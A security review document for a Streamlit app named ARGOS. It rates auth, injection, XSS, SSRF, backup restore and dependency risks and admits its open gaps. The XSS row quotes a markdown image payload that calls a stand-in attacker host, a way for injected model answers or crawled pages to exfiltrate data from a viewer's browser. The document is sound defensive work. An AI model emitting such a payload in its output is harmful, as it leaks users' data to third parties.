# Security review

Reviewed 19 Dec 2026 against a 20-point "why vibe-coded apps fail" checklist. Static review of the code plus automated tests;
no external penetration test. Re-run `pip-audit -r requirements.lock.txt` before each deploy.

| Area | Status | Notes |
|---|---|---|
| API keys in the frontend | OK | Streamlit runs server-side. Keys come from env/secrets, `Settings.gemini_api_key` has `repr=False`, nothing logs them. Provider error text is now scrubbed of key-shaped strings (`gemini_provider._redact`). |
| Auth / role checks | **Open by default** | There are no user accounts. Set `ARGOS_APP_PASSWORD` on any public URL (constant-time compare, growing delay, and after 30 wrong passwords in 10 minutes, across all sessions, logins pause). Without it anyone with the link can spend your Gemini quota, crawl, restore, delete and change the tier. The pause is per server process and also delays the owner during an attack. Use a long password. |
| SQL injection | OK | SQLAlchemy Core with bound parameters. The only literal SQL is fixed `PRAGMA` strings. Uploaded SQLite files are opened read-only and queried with fixed statements. |
| XSS | OK | Every dynamic value in HTML goes through `e()`. **Fixed:** markdown-rendered text (model answers, crawled/fetched pages, competitor names) is now escaped with `md()`, so an injected `![](https://attacker/?q=..)` cannot make the viewer's browser call out. |
| Passwords | N/A | The only secret is the optional app password, kept in env/secrets and never stored. |
| CORS / CSRF | OK | `enableXsrfProtection = true`; CORS left at Streamlit's default. |
| `.env` in git | OK | `.env`, `data/` are in `.gitignore`; only `.env.example` ships. |
| Rate limits | Partial | Crawler delay + robots.txt, per-run and daily provider caps, and monthly caps that now cover hand-started runs as well as agents. No per-IP limit on the web UI itself (use a reverse proxy if you need one). |
| IDOR | OK for this design | A workspace is chosen in server-side session state, not a URL id. The agent re-run executor filters prompt ids to the approval's own workspace. Repository by-id methods are not workspace-scoped; fine for a single-tenant app, but scope them before adding multi-user accounts. |
| Outdated packages | **One open** | `pip-audit` on `requirements.lock.txt` (24 Dec 2026): one advisory for `pillow` 13.0.0 (CVE-2026-137940), installed by Streamlit; no newer release was available. ARGOS does not accept image uploads. Re-check before deploying. |
| SSRF / redirects | OK | Private/loopback/link-local blocked, DNS re-checked, redirects re-validated, size caps, robots.txt respected. **TLS verification is never disabled.** |
| Backup / restore | **Fixed** | Restore is atomic and non-destructive, checks marker, checksum, table/column allow-list, sizes. The checksum detects damage, not tampering (anyone can recompute it), so a backup is treated as untrusted data: restored agents come back disabled, and (new) restored approvals that were `approved`/`running` come back `pending`, so a file can never carry in a human decision. |
| Errors / logs | OK | Users see short messages; no stack traces or secrets rendered. |
| Backups of the DB itself | Your job | On hosts with an ephemeral disk, export a JSON backup (Settings → Backup) or use `DATABASE_URL`. |

Known limits: the tier selector is a demo toggle (use `ARGOS_LOCK_TIER=1` publicly); a 200 MB upload cap (`maxUploadSize`) is generous for a small host; there are no audit logs of who approved what (single shared user).
